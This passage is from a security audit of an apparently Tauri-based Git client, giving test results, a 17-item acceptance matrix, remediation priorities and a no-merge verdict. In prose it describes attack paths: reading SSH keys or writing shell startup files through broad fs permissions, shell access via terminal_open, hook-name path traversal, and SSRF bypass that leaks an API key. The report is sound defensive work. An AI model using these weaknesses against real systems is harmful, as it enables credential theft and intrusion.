| 64 | **LOW** | OPS | `emit_op_done`/`emit_op_error` failures are only `log::warn!`ed; dialog decline emits zero lifecycle events | `commands/events.rs`; `op_manager.rs:465-467` |
| 65 | **INFO** | GIT-1 | `read_file_text` and `get_hook_content` are arbitrary-read exfiltration primitives | `projects.rs:857`; `git.rs:2503-2516` |

---

## 5. Test commands and exact results

### 5.1 Commands run

| # | Command | Exit | Result |
|---|---|---|---|
| 1 | `cargo fmt --manifest-path src-tauri/Cargo.toml --check` | **0** | clean |
| 2 | `cargo clippy --manifest-path src-tauri/Cargo.toml --all-targets -- -D warnings` | **0** | clean, no warnings |
| 3 | `npx tsc --noEmit` | **0** | clean |
| 4 | `cargo test` (default sandbox) | **101** | 181 passed / **4 failed** |
| 5 | `cargo test` (with PTY access, `danger-full-access`) | **0** | lib: `running 185 tests / test result: ok. 185 passed; 0 failed`; `tests/file_list_lifecycle.rs` 2 passed; `tests/submodule_rows.rs` 4 passed → **191 total, 0 failed** |
| 6 | `npx vitest run` | **0** | 107 test files, **671/671 passed** |
| 7 | `npx vitest run` × 3 (repeatability) | 0 / 101 / 0 | run 1: 670/671; run 2: 670/671; run 3: 671/671 |

Toolchain: cargo 1.95.0, rustc 1.95.0, node v24.18.1.

### 5.2 The 4 Rust failures in run #4 — cause identified, **not** a code defect

All four fail with the identical error:

```
failed to open pty: failed to openpty: Os { code: 1, kind: PermissionDenied, message: "Operation not permitted" }
```

- `commands::terminal::tests::exited_sessions_keep_meta_until_closed`
- `commands::terminal::tests::kill_all_reaps_every_session`
- `commands::terminal::tests::list_preserves_insertion_order`
- `commands::terminal::tests::spawned_session_supports_write_resize_and_close`

**Root cause proven environmental:** `python3 -c "os.openpty()"` fails in the audit shell with `[Errno 1] Operation not permitted`, and `/dev/pts` does not exist there. Re-running under `danger-full-access` made `openpty` succeed and all 20 `commands::terminal` tests pass. This is a sandbox limitation, not a regression.

### 5.3 The vitest failures — cause identified, **not** P0-related, **not** "flaky without cause"

| Run | Result | Failing test |
|---|---|---|
| 1 | 670/671 | `src/App.terminalToggle.test.tsx > App in-app terminal toggle: default chord > Ctrl+\` (no Shift) opens the panel and Ctrl+\` again closes it` (2146 ms) |
| 2 | 670/671 | `src/App.cmdW.test.tsx > App Cmd+W precedence > (a) dialog-open Cmd+W is intercepted and closes the dialog` (1393 ms) |
| 3 | 671/671 | — |

The two failures the implementation report attributed to "timing flakes" are **reproducible and intermittent**. The **failing test identity varies between runs**, which is the signature of a shared timing race in the global keyboard-shortcut / dialog handler under full-suite parallel load — not a deterministic defect and not caused by the P0 change. Each passes in isolation and fails under load. The report's label of "flaky" is therefore imprecise: the cause is identified (a global-keyboard-handler timing race under parallel load), it is repeatable, and it is unrelated to the P0 security work. It should be fixed (serialize the shortcut tests or await the handler) but it is not a merge blocker for security.

### 5.4 Test-evidence caveats that invalidate green results

1. **`kill_all_terminates_and_reaps_the_shell_process` (`terminal.rs:1094-1121`) silently skips when PTY is unavailable:**
   ```rust
   let Ok((session, _reader)) = TerminalSession::spawn("", 80, 24)
       else { eprintln!("skipping: pty unavailable in this environment"); return; };   // :1099-1102
   ```
   In the sandboxed run it reported **ok** while skipping. A green result there is **not** evidence of reaping. The implementation report cites this test as TERM-1/TERM-3 evidence.
2. **`OpManager::run` is never invoked by any test.** `services/op_manager.rs:575-688` has 7 tests covering `hash_targets`, `consume_ticket`, `requires_confirmation` flags, event labels, `CancelToken` in isolation, and `RepoLocks::acquire` in isolation. `run` takes `&AppHandle`, which cannot be constructed in a unit test (`noop_app()` at `:579-581` returns `None` and exists only to silence an unused warning). Untested: panic inside `f`, timeout, cancel-races-completion, terminal-event counting, dialog decline, `list_active_ops` returning `TimedOut`, lock exclusivity against a real `run`, `sync_project` panic, and the 7 routed commands that ignore the cancel token.
3. **The credential tests validate a simulated world.** All 4 tests in `credential_store.rs:125-265` use `FakeBackend`, an in-memory `HashMap` (`:132-172`). `KeychainBackend` — the only code that runs in production — is **never executed**. `askpass_script_resolves_keychain_not_env_secret` (`git_service.rs:5152-5163`) only greps the script text and its negative assertion is **vacuous**: `!text.contains("GIT_CREDS_SECRET\"")` passes while the script *does* reference `"$GIT_CREDS_SECRET_FILE"`. `git_cmd_passes_credential_id_never_secret` (`:5168-5218`) inspects `cmd.get_envs()` for a keychain-backed credential only — the degraded `GIT_CREDS_SECRET_FILE` branch, the `0600` mode, the stale cache and file cleanup are untested, and no test asserts file permissions.
4. **The SSRF tests are pure classifier tests.** `llm_service.rs:1160-1216` has exactly 3 tests, all using **literal IPs**, so the `to_socket_addrs()` branch (`:710-727`) is never executed. No test covers a hostname/DNS path, IPv4-mapped IPv6, a connection path, redirect blocking, DNS pinning, or proxies.
5. **`merge_conflict_is_preserved_and_abort_restores` (`git_service.rs:5102-5140`) never asserts the worktree contains conflict markers**, so `P0_ACCEPTANCE_MATRIX.md:56` ("conflict marker file") overstates the test.
6. **No terminal test ever spawns a descendant**, so `kill_process_tree` (`:553-572`) is entirely untested. All three `reap_idle_*` tests (`:1286-1326`) build entries via `manager_with` (`:1136-1149`), which pushes `session: None`, so the live-session kill branch (`:411-424`) and `mark_exited`'s reap + detached-thread path (`:365-377`) are never executed.
7. **Git data safety coverage gaps:** every cherry-pick path, `merge_no_ff`, `merge_squash`, untracked-file clobber on FF, detached-HEAD FF, `delete_branch` on unborn HEAD / current branch / upstream-merged, `replay_history` atomicity + reflog + author/committer/date fidelity + merge-in-range, kill/timeout behaviour, `merge_continue`, `cherry_pick_continue/abort`, `checkout_commit` during an in-progress operation, and `.safe()` vs untracked files are **not covered by any test**.

---

## 6. Updated 17-item acceptance matrix

| ID | Acceptance criterion | Report | **Audit** | Basis |
|---|---|---|---|---|
| **GIT-1** | No backend destructive operation executes without a native confirmation bound to op + canonical repo + exact targets | 🟡 | **PARTIALLY_FIXED** | Mechanism is genuinely backend-enforced and unbypassable for the 10 routed commands (`git.rs:45` hard-codes `ticket: None`; `op_manager.rs:441-470`; tickets single-use/120 s/bound at `:377-397`). But coverage is ~18 % (10 of ~57); 12 destructive commands have no backend gate; `toggle_hook`/`create_archive`/`save_gitignore` have path-traversal/overwrite defects; `terminal_open`/`terminal_write` give any renderer arbitrary shell execution, mooting the model. |
| **GIT-2** | A merge conflict must leave native conflict state and must not hard-reset the worktree; abort restores pre-merge state | ✅ | **PARTIALLY_FIXED** | Merge conflict path verified correct (no hard reset, correct `MERGE_HEAD`/`MERGE_MSG` in the right gitdir, `git merge --abort` and `git commit --no-edit` both work). But cherry-pick never applies anything and reports success (CRITICAL); FF force-checkouts over untracked files (CRITICAL); the app's own `commit` cannot complete a merge (1-parent + stuck `state=Merge`) and `git_merge_continue` is unreachable from the UI; `merge_squash` leaves a merge state; detached-HEAD FF creates `refs/heads/HEAD`. |
| **GIT-3** | Checkout of a commit must not silently discard uncommitted changes | ✅ | **VERIFIED_FIXED** | `git_service.rs:4435-4449`: `ensure_worktree_clean` + `CheckoutBuilder::new().safe()` + `set_head_detached` only after success. No force path exists (only `:841` `discard_file` and `:1544` merge FF use `force()`). `.safe()` empirically verified to refuse untracked-overwrite, modified and staged changes while leaving unrelated untracked files alone. Residual (no `ensure_clean_state`) is a GIT-6 gap. |
| **GIT-4** | Deleting an unmerged branch must be refused unless force is explicitly requested; batch delete must not force | ✅ | **PARTIALLY_FIXED** | `graph_descendant_of(head, tip)` order verified correct; `delete_merged_branches` re-verifies and never forces; UI cannot reach `force=true`. But `git_service.rs:1471-1484` `_ => true` deletes unmerged branches without force on unborn/orphan HEAD — reproduced, `main` deleted, `dangling commit 434dc3a…`. |
| **GIT-5** | `drop_commit` must remove the dropped commit's content, refuse root/merge/detached/dirty, preserve reflog and native conflicts | ✅ | **PARTIALLY_FIXED** | All six refusals present (`:3857`, `:3858`, `:3863`, `:3879`, `:3884`, `:3886`, `:3891`); `git rebase --onto` leaves native rebase state and working continue/abort; git-provided `ORIG_HEAD`/reflog recoverability. But a merge commit inside `target..HEAD` is **not** refused and history is silently flattened (reproduced); recoverability is never verified or surfaced; abort-on-non-conflict can discard an in-flight rebase. |
| **GIT-6** | Mutating operations must refuse when another Git operation is in progress and when the worktree is dirty | ✅ | **PARTIALLY_FIXED** | `ensure_clean_state` (`repo.state()`) is sound — verified to detect MERGE_HEAD/CHERRY_PICK_HEAD/REVERT_HEAD/`rebase-merge`/`rebase-apply` — and is applied to merge ×3, cherry ×2, reword, drop, amend, revert. But `ensure_worktree_clean` excludes untracked files, exactly what the FF force-checkout needs; `checkout_commit` has no `ensure_clean_state`; cherry-pick's conflict state is invisible so no guard can help; no `index.lock` handling. |
| **SEC-1** | Git credentials in the OS keychain, never over IPC/env/logs, write→verify→clear, explicit degraded mode | ✅ | **PARTIALLY_FIXED** | The IPC DTO redaction, removal of `GIT_CREDS_SECRET`, askpass-by-id design, write→verify→clear ordering and log hygiene are genuinely implemented and verified. But **the keychain storage never happens** (mock store), plaintext stays in a `0644` DB, temp secret files are never deleted and serve stale secrets, credential saving is impossible, and degraded mode is silent. The claim "stored in the OS keychain" is false. |
| **SEC-2** | LLM API key in the keychain, blanked on disk, never returned raw; write→verify→clear | ✅ | **NOT_FIXED** | The key is **destroyed** by both `migrate_llm_key` (`:114-121`, same-`Entry` "verification") and `set_llm_api_key` (`:216-229`, no verification); it is still returned raw by `get_settings`/`update_settings`/`update_settings_partial` and persisted as plaintext in degraded mode; the last 4 characters leak via `get_llm_api_key`. |
| **SEC-3** | Settings export/import must never contain secrets | ✅ | **VERIFIED_FIXED** | `ExportData` omits git credentials entirely; export clears `api_key`/`key_in_keychain`; import strips an injected key. **No secret reaches the export file.** Non-leak defects remain (import wipes the local keychain flag and can set `allow_local_network`; the file is written `0644`) but they are not SEC-3 violations. |
| **SEC-4** | LLM endpoint validated (scheme + resolved IP), redirects disabled, local opt-in | ✅ | **PARTIALLY_FIXED — NOT FULLY VERIFIED** | Scheme allow-list, a comprehensive v4/v6 blocklist incl. IPv4-mapped IPv6 and CGNAT, fail-safe `allow_local_network` default, `redirect::Policy::none()` on the single client used by all three request paths, validation on every LLM network path, and no URL-host rewriting (TLS/SNI intact) are all delivered. **DNS pinning is absent and `.no_proxy()` is absent**, so DNS rebinding and env-proxy bypass are both open. Per the brief: SEC-4 is **NOT FULLY VERIFIED** and must not be reported ✅. |
| **SEC-5** | Remove arbitrary code execution surface; filesystem scope restricted to what is needed | 🟡 | **PARTIALLY_FIXED** | `shell:allow-execute`/`allow-spawn` removed and `open` regex-gated to http(s)/mailto/tel, so no command execution from the webview. But `fs:allow-read-text-file` + `fs:allow-write-text-file` over `$HOME/**`/`$APPDATA/**` remain (read `~/.ssh/id_rsa`, write `~/.zshrc`/LaunchAgents → RCE + persistence), and `read_file_text` bypasses the fs ACL with an unscoped arbitrary read. |
| **SEC-6** | No user/remote-controlled string may reach a raw-HTML sink unescaped | ✅ | **VERIFIED_FIXED** | All three sinks (`DiffViewer.tsx:191`, `:202`, `:242`) escape-first with a correct `escapeHtml`; header and body rows both escaped; no file path/author/message reaches a sink; no `t()` output reaches a raw-HTML sink; markdown/terminal/commit/branch rendering use text nodes or xterm. Residuals: `escapeValue: false` still set (latent), unguarded `indexOf(">")`, xterm OSC-8 clickable links. |
| **OPS-1** | A panicked/timed-out/failed operation must always clear its tracker, emit exactly one terminal event, and not block the next op | 🟡 | **PARTIALLY_FIXED** | `OpManager::run` is correct (`catch_unwind` inside the blocking closure at `:500`, `AppError::Panic` at `:550`, exactly one terminal event at `:553-556`, entry + lock cleanup at `:559-560`); `run_tracked_op` (`git.rs:730-771`) correctly `match`es the join result. But `sync_project` (`git.rs:1541-1597`) still has the exact original bug, 16 more commands `?`-return on panic after `emit_op_start`, the timeout path can hold the lock permanently, and `OpManager::run` has **no test at all**. |
| **OPS-2** | Cancellation must actually stop the running work for every cancellable operation | 🟡 | **NOT_FIXED** | 7 of 10 routed destructive commands take `move \|_cancel\|` and never read the token, so a cancel runs the mutation to completion and then returns `Err(Cancelled)` — the UI says "cancelled" after the working tree is destroyed. `cancel_git_op` always returns `Ok(())`. `run_with_timeout` checks the flag before `try_wait()`, so a cancel racing with completion is reported as **success**. Cancellation serialises as `{"type":"other","code":null}`. |
| **TERM-1** | Terminal child processes must be reaped (no zombies) on kill **and on natural exit** | ✅ | **PARTIALLY_FIXED** | `kill()` calls `wait()` on every path with no early return; `try_reap()` genuinely reaps; concurrent `wait`/`try_wait` on the same handle is provably safe (std caches status — verified empirically, and post-reap `kill()` is a no-op). But the 60 s give-up leaves an **unreapable** child and a permanent zombie (reproduced with `exec sleep 300 </dev/null >/dev/null 2>&1`), `Err(_) => break` treats EINTR as EOF, and `try_reap` maps `Err` to `true`. |
| **TERM-2** | No global terminal mutex may be held while performing blocking PTY I/O | ✅ | **PARTIALLY_FIXED** | `write` (`:283-300`) and `resize` (`:302-320`) correctly clone the `Arc<TerminalSession>` out of the `entries` lock before the blocking I/O; the reader thread takes no mutex. But `close` (`:338-347`) and `kill_all` (`:324-331`) hold the global mutex across `session.kill()` (a full `refresh_processes(All)` plus an unbounded `wait()`), `reap_idle` (`:402-425`) holds it across one full refresh per entry, and `terminal_write`/`terminal_resize` are `async fn` with 100 % blocking bodies and **no `spawn_blocking`**, so a blocked `write_all` pins a tokio worker. |
| **TERM-3** | All terminal processes (and descendants) must be terminated on application exit | ✅ | **PARTIALLY_FIXED** | Enumeration precedes signalling and the direct child is proven reaped by a real test. But reparented/setsid'd/newly-forked descendants survive (no process-group kill despite `setsid()`), `System::new()` failure returns early, `RunEvent::Exit` is the only hook (nothing on panic/crash), `kill_all` blocks the exit path with unbounded `wait()`, and the `reap_idle` stale-pid defect can SIGKILL an unrelated process tree after PID reuse. |

**Audit tally:** `VERIFIED_FIXED` **3** (GIT-3, SEC-3, SEC-6) · `PARTIALLY_FIXED` **12** (GIT-1, GIT-2, GIT-4, GIT-5, GIT-6, SEC-1, SEC-4, SEC-5, OPS-1, TERM-1, TERM-2, TERM-3) · `NOT_FIXED` **2** (SEC-2, OPS-2) · `NOT_VERIFIABLE` **0**. Total 17.

**Report tally (for comparison):** ✅13 · 🟡4 · ❌0.

### 6.1 Global acceptance criteria (plan §12)

| # | Criterion | Report | **Audit** | Note |
|---|---|---|---|---|
| 1 | No destructive operation bypasses backend confirmation | 🟡 | **NOT MET** | ~18 % coverage; 12 destructive commands ungated; `terminal_open`/`terminal_write` = RCE |
| 2 | No user work is lost by any new code path | ✅ | **NOT MET** | FF untracked clobber (R1), `delete_branch` on unborn HEAD (R3), LLM key destruction, cherry-pick empty commit |
| 3 | Native Git conflict state is preserved (not hard-reset) | ✅ | **PARTIAL** | Merge yes; cherry-pick creates no state at all and `abort_to_head` remains at `:1969` |
| 4 | One OpManager; canonicalized repo keys; lock held until the worker stops | ✅ | **PARTIAL** | Correct for 10 commands; lock can be held permanently; 47 commands take no lock |
| 5 | Exactly one terminal event per operation; distinct panic/cancel/timeout/error | ✅ | **PARTIAL** | Correct inside `OpManager::run`; 17 legacy commands emit none on panic; dialog-decline emits none; cancellation serialises as `other`/`code:null` |
| 6 | Secrets never cross IPC/logs/env/exports; keychain write→verify→clear | ✅ | **NOT MET** | LLM key crosses IPC and is destroyed; git secrets stay plaintext; no keychain at all |
| 7 | SSRF controls with opt-in local | ✅ | **NOT MET** | No DNS pin, no `no_proxy()`; opt-in can be flipped by import or renderer |
| 8 | Terminal: reap + descendant kill + no global lock during PTY I/O | ✅ | **PARTIAL** | Zombies on natural exit; descendants survive; global lock held across kill/wait |
| 9 | `cargo fmt --check` + `cargo clippy -D warnings` clean | ✅ | **MET** | Both verified exit 0 |
| 10 | Regression tests assert real repo contents/refs | ✅ | **PARTIAL** | Real for merge/checkout/branch/delete; vacuous for credentials, SSRF, OpManager, terminal descendants, and all cherry-pick paths |
| 11 | No new dependencies / no orchestration / stack preserved | ✅ | **MET** | `Cargo.toml`, `Cargo.lock`, `package.json`, `package-lock.json`, `tauri.conf.json` all unchanged |

**Additional plan §12 criterion violated and not disclosed by the report:** *"no `abort_to_head` calls remain."* `abort_to_head` is defined at `git_service.rs:94` and still called at `:1617` (`merge_branch`, commit failure), `:1727` (`merge_no_ff`, commit failure), `:1880` (`cherry_pick`, commit failure), **`:1969` (`cherry_pick_range`, ON CONFLICT)**, and `:2018` (`cherry_pick_range`, commit failure).

---

## 7. Prioritized remediation list

### P0 — must fix before merge (data loss / credential destruction / RCE)

1. **Enable the real macOS Keychain.** Add `features = ["apple-native"]` to `src-tauri/Cargo.toml:41`. This single line is the highest-value fix: without it the entire keychain layer is a no-op that additionally destroys the user's LLM API key. **Then** re-audit `migrate_llm_key` / `set_llm_api_key`: they must build a **fresh** `Entry` for the read-back (as `credential_store.rs` does) so a per-`Entry` store cannot trivially satisfy the comparison, and `set_llm_api_key` must gain read-back verification. Ship a migration that does **not** clear the plaintext until a read-back through a *separate* `Entry` matches.
2. **Fix or remove `cherry_pick` / `cherry_pick_range`.** Either switch to `repo.cherrypick()` (which writes `CHERRY_PICK_HEAD` and the worktree) or to the CLI (`git cherry-pick` / `git cherry-pick --continue` / `--abort`), and **use the `Index` returned by `cherrypick_commit`** rather than discarding it. Until then, the feature silently corrupts history with empty commits and reports success.
3. **Stop force-checkouting on fast-forward merge.** Replace `CheckoutBuilder::new().force()` at `git_service.rs:1544` with `.safe()`, and extend `ensure_worktree_clean` to include untracked files for the FF path (or add a dedicated `ensure_no_untracked_conflicts`). Correct the false comment at `:3626`.
4. **Fix `delete_branch` on unborn/orphan HEAD.** `git_service.rs:1471-1484`: when `head_oid` is `None`, refuse unless `force` is set. Remove the `_ => true` arm and the false "nothing can be lost" comment.
5. **Gate or remove the PTY terminal.** `terminal_open` / `terminal_write` are an unauthenticated RCE primitive for any renderer compromise. Either require a native confirmation for `terminal_open` with a non-registered `cwd`/`command`, restrict `cwd` to canonicalized registered project paths, and remove the `command` parameter — or accept that the entire GIT-1 threat model is advisory and document it as such.
6. **Stop the secret-file leak.** `git_service.rs:1250-1278`: delete the temp file on drop / process exit (do not call `file.keep()`), invalidate the cache on rotation and on `delete_git_credential`, and fix the stale-cache early return at `:1259-1261`.
7. **Add DNS pinning and proxy isolation.** Build a per-request client with `ClientBuilder::resolve(host, SocketAddr::from((validated_ip, port)))` using the **already-validated** address (or `.resolve_to_addrs`), and add `.no_proxy()`. **Do not** "fix" pinning by rewriting the URL to the IP — that breaks certificate validation; `ClientBuilder::resolve` maps host→addr while preserving the URL host, so SNI and hostname verification stay correct.

### P1 — high severity, fix before or immediately after merge

8. Route the 12 ungated destructive commands through `OpManager::run` (`git_discard_file`, `git_apply_patch`, `git_squash_commits`, `git_cherry_pick`, `git_cherry_pick_range`, `git_rebase`, `git_reword_commit`, `git_drop_commit`, `git_revert_commit`, `git_amend_commit`, `git_delete_remote_branch`, `push_all`/`push_ahead`/`sync_all`) and add `ops: State<OpManager>` to `execute_task_workspace_plan`. Pass real target lists (e.g. `git_clean_preview` output for `git_clean_execute`) instead of `&[]`.
9. Sanitize `toggle_hook`'s `name` (reject any path separator or `..`; canonicalize and assert the result is inside `hooks_dir`), validate `create_archive`'s `output_path`, and add `validate_repo_path` to `save_gitignore`. Remove or scope `read_file_text`.
10. Wire the cancel token into the 7 routed commands that ignore it, or make them non-cancellable and have `cancel_git_op` return the real `ops.cancel(id)` result. Fix `run_with_timeout` to check the flag **after** `try_wait()`, and return `AppError::Cancelled` instead of `AppError::Other("Operation cancelled")`.
11. Fix `sync_project` and the 16 other `emit_op_start`-then-`?` commands (use `run_tracked_op` or `OpManager::run`); add a `Drop` backstop and a reaper for the timeout path so a wedged worker cannot hold a repo lock forever.
12. Fix `reap_idle` (`terminal.rs:411-424`): `take()` the session, set `meta.exited`, and validate the pid in `kill_process_tree` against `start_time()` before signalling. Add a process-group kill (`killpg`) to cover reparented/setsid'd descendants, and add a `panic::set_hook` + signal handler so a crash still reaps.
13. Fix `mark_exited`'s 60 s give-up (`terminal.rs:358-383`): keep the session reachable (or hold the `Child` in a manager-owned "pending reap" set) so `kill_all`/`close` can still wait on it; do not treat `Err(_)` in the reader loop as EOF.
14. Restrict the fs capability scope: remove `$HOME/**` and `$APPDATA/**` from `fs:allow-read-text-file`/`fs:allow-write-text-file` (or drop those permissions entirely and route file I/O through validated commands). Add `form-action 'self'` to the CSP.
15. Remove the raw `llm.api_key` from `get_settings` / `update_settings` / `update_settings_partial` (return a redacted DTO; accept the key only via `set_llm_api_key`), and stop `LlmSettings.tsx` from silently persisting the key as plaintext on failure.
16. Fix `commit` (`git_service.rs:968-1008`) to include `MERGE_HEAD` as a second parent, and expose `git_merge_continue` in the UI so a conflicted merge can actually be completed.
17. Add `ensure_clean_state` to `checkout_commit`; fix `merge_squash`'s conflict path to `cleanup_state` (or to write squash-appropriate state); refuse `drop_commit` when a merge commit exists inside `target..HEAD`.

### P2 — medium/low, schedule

18. Report a conflicted `git_revert_commit` as a failure, not success (`git.rs:804-807`).
19. Add `index.lock` detection and cleanup; add process-group kill and `GIT_EDITOR` to `git_cmd`; pass a cancel flag through `run_cli`.
20. Block `allow_local_network` and re-validate `endpoint` on `import_all_settings`; require confirmation for renderer-side changes to `llm.endpoint` / `allow_local_network`.
21. Restrict `list_llm_models` to the stored endpoint (or require the key to be re-entered) so a renderer cannot exfiltrate the keychain key to an arbitrary host.
22. Require `https` for non-loopback endpoints unless `allow_local_network` is on; add the missing IP ranges to `is_blocked_ip`; add a timeout around `to_socket_addrs()`; truncate error bodies.
23. `chmod 0600` the SQLite DB, WAL and `settings.json` at creation (`db/schema.rs:30-57`).
24. Add `#[serde(skip)]` to `GitCredential::secret`, and add a test asserting no credential DTO serializes a secret.
25. Make degraded mode explicit in the UI (a keychain badge on `GitCredentialView`; a visible warning when a credential is stored unencrypted).
26. Replace `hash_targets`' `DefaultHasher` with a cryptographic hash; validate ticket targets against the repository rather than trusting the renderer.
27. Add `ensure_clean_state` coverage for `merge_with_strategy`; make the `reap_idle`/`try_reap` error paths distinguishable; give `kill_all` a bounded wait.
28. Fix `ProjectCard`/`ProjectList` `open(project.path)` (it can never pass the open-scope regex) or remove the affordance.
29. Serialize or await the global-keyboard-handler tests so `App.terminalToggle` / `App.cmdW` stop failing under parallel load.
30. Replace the vacuous assertion in `askpass_script_resolves_keychain_not_env_secret` and add real-backend credential tests, real hostname/proxy/pinning SSRF tests, an `OpManager::run` harness (mock `AppHandle` or an integration test), terminal descendant tests, and cherry-pick tests.

---

## 8. Is the current implementation safe to merge?

> ## **No. Do not merge.**
>
> The implementation contains real, well-built security machinery — the `OpManager` native-dialog gate, the `catch_unwind` boundary, the repo-lock ownership transfer on timeout, the SSRF IP classifier, the escape-first diff rendering, and the `checkout_commit` `.safe()` semantics are all genuine and correct. It is a substantial improvement over the pre-P0 baseline.
>
> **But it is not safe to merge**, for five independent reasons, any one of which is sufficient:
>
> 1. **It destroys user data on upgrade.** With `keyring` compiled without `apple-native`, `migrate_llm_key` "verifies" the LLM API key against a per-`Entry` mock store, clears the plaintext, and drops the credential — an irreversible loss on the first launch after upgrade. The same defect makes every git credential permanently plaintext in a world-readable SQLite DB, makes saving a credential impossible, and makes the askpass `security` call unable to ever resolve. The acceptance matrix marks SEC-1 and SEC-2 ✅.
> 2. **It silently corrupts Git history.** `cherry_pick` and `cherry_pick_range` discard the `Index` returned by `libgit2`'s `git_cherrypick_commit`, so they never apply anything, create an empty commit, and report `success: true`. The conflict branch is dead code, and no `CHERRY_PICK_HEAD` is written, so the new `--continue`/`--abort` commands cannot work. The acceptance matrix marks GIT-2 ✅.
> 3. **It silently loses working-tree data.** A fast-forward merge force-checkouts over untracked user files; `delete_branch` deletes unmerged branches without `force` when HEAD is unborn or orphaned; `drop_commit` flattens merge commits inside the dropped range. The acceptance matrix marks GIT-2, GIT-4, GIT-5 and GIT-6 ✅ and criterion 2 ("No user work is lost by any new code path") ✅.
> 4. **The authorization model is bypassable by design.** `terminal_open` and `terminal_write` give any renderer arbitrary shell execution with no confirmation, and only 10 of ~57 mutating commands route through the confirmation gate. Twelve destructive commands — including `git_discard_file` (deletes files from disk) and `git_delete_remote_branch` (destroys shared remote state) — have no backend gate at all. Separately, `toggle_hook` allows arbitrary file rename via path traversal and `create_archive` allows arbitrary file overwrite.
> 5. **SEC-4 is not fully verified.** DNS pinning and `.no_proxy()` are both absent, so DNS rebinding and an inherited proxy environment variable each bypass the private-address blocklist and can deliver the Bearer API key to an internal host. Per the audit brief, this must be reported as NOT FULLY VERIFIED, not ✅.
>
> **The acceptance matrix's ✅13 / 🟡4 / ❌0 tally is not supported by the code.** Independent verification supports ✅3 / 🟡12 / ❌2. Three of the four ✅ marks for the security-critical findings (SEC-1, SEC-2, SEC-4) are not defensible, and four of the six GIT marks (GIT-2, GIT-4, GIT-5, GIT-6) overstate the fix.
>
> **What is genuinely ready:** the tooling gates are clean (`cargo fmt --check`, `cargo clippy --all-targets -- -D warnings`, `npx tsc --noEmit` all exit 0), the full Rust suite passes (191 tests) once PTY access is available, and the full frontend suite passes (671 tests) with two reproducible load-related timing races that are unrelated to the P0 work. `GIT-3` (checkout safety), `SEC-3` (export/import secret hygiene) and `SEC-6` (HTML escaping) are verified fixed and need no further work.
>
> **Recommended path:** fix the seven P0 items in §7 (the keyring feature flag alone resolves the largest single cluster), then re-run this audit against the twelve `PARTIALLY_FIXED` findings. The remaining work is largely mechanical — routing commands through `OpManager::run`, replacing `?`-returns with `run_tracked_op`, and adding the missing guards — but it must be done and re-verified before this branch is merged.
